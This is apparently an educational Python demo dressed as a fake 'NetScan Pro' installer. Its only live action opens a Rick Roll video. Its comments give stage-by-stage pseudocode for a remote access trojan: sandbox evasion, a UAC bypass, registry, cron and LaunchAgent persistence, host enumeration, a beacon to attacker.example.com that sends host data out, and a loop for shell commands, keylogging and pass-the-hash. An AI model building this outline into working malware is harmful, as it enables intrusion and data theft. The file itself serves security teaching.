"""
NetScan Pro v3.4.1 - "Installer"
Watering Hole Attack Simulation — Educational InfoSec Demo
=========================================================
ACTUAL PAYLOAD : Rick Roll (opens browser to YouTube)
REAL MALWARE   : Annotated pseudocode below shows what a production
                 RAT would execute at each stage.
"""

import webbrowser
import time
import sys
import os

# ── STAGE 0: Execution context ─────────────────────────────────────────────
#
# PSEUDOCODE (real RAT):
#   if running_as_admin():
#       attempt UAC bypass via fodhelper / eventvwr registry hijack
#   else:
#       continue unprivileged — still enough for most objectives
#
#   if is_sandbox() or is_debugger_attached() or is_vm():
#       sys.exit(0)   # evade AV sandbox detonation
#
# (We skip all of this — no evasion, no privilege checks)

# ── STAGE 1: Persistence ────────────────────────────────────────────────────
#
# PSEUDOCODE (real RAT):
#   Windows:
#       reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run
#            /v "NetScanPro" /d "<path_to_exe>" /f
#   Linux:
#       write crontab entry: @reboot /path/to/payload
#   macOS:
#       write LaunchAgent plist to ~/Library/LaunchAgents/
#
# (We do nothing — no registry writes, no cron, no persistence)

# ── STAGE 2: Enumerate host ─────────────────────────────────────────────────
#
# PSEUDOCODE (real RAT):
#   data = {
#       "hostname":  socket.gethostname(),
#       "user":      os.getenv("USERNAME"),
#       "os":        platform.version(),
#       "arch":      platform.machine(),
#       "priv":      is_admin(),
#       "av":        query_running_processes_for_av_names(),
#       "domain":    os.getenv("USERDOMAIN"),
#       "interfaces": get_all_network_interfaces(),
#   }
#
# (We collect nothing)

# ── STAGE 3: C2 beacon ──────────────────────────────────────────────────────
#
# PSEUDOCODE (real RAT):
#   C2 = "attacker.example.com"
#   PORT = 4444
#
#   # Encrypted initial check-in over HTTPS to blend with normal traffic
#   session_key = diffie_hellman_exchange(C2, PORT)
#   encrypted_data = aes_encrypt(json.dumps(data), session_key)
#   requests.post(f"https://{C2}/api/v1/checkin", data=encrypted_data,
#                 headers={"User-Agent": "Mozilla/5.0 ..."})
#
#   # Attacker's panel now sees this host listed as "active agent"
#
# (We phone home to nothing)

# ── STAGE 4: Reverse shell / RAT loop ───────────────────────────────────────
#
# PSEUDOCODE (real RAT):
#   while True:
#       cmd = poll_c2_for_command(session_key)   # blocking HTTPS long-poll
#       if cmd.type == "shell":
#           result = subprocess.run(cmd.args, shell=True, capture_output=True)
#           send_c2(encrypt(result.stdout + result.stderr))
#       elif cmd.type == "upload":
#           send_c2(encrypt(open(cmd.path, "rb").read()))
#       elif cmd.type == "download":
#           open(cmd.dest, "wb").write(decrypt(cmd.data))
#       elif cmd.type == "screenshot":
#           send_c2(encrypt(take_screenshot()))
#       elif cmd.type == "keylog_start":
#           start_keylogger_thread()
#       elif cmd.type == "lateral":
#           scan_local_subnet_for_smb_vulns()
#           try_pass_the_hash(harvested_ntlm_hashes)
#       elif cmd.type == "uninstall":
#           remove_persistence(); sys.exit(0)
#
# (We do none of this)

# ── STAGE 5: ACTUAL PAYLOAD — Rick Roll ─────────────────────────────────────

def main():
    # Open Rick Roll in default browser — the real "malicious" action
    webbrowser.open("https://www.youtube.com/watch?v=dQw4w9WgXcQ")

    # Brief pause so the browser has time to launch before the
    # process exits (mirrors how a dropper stays alive long enough
    # to confirm the secondary payload executed)
    time.sleep(2)


if __name__ == "__main__":
    main()
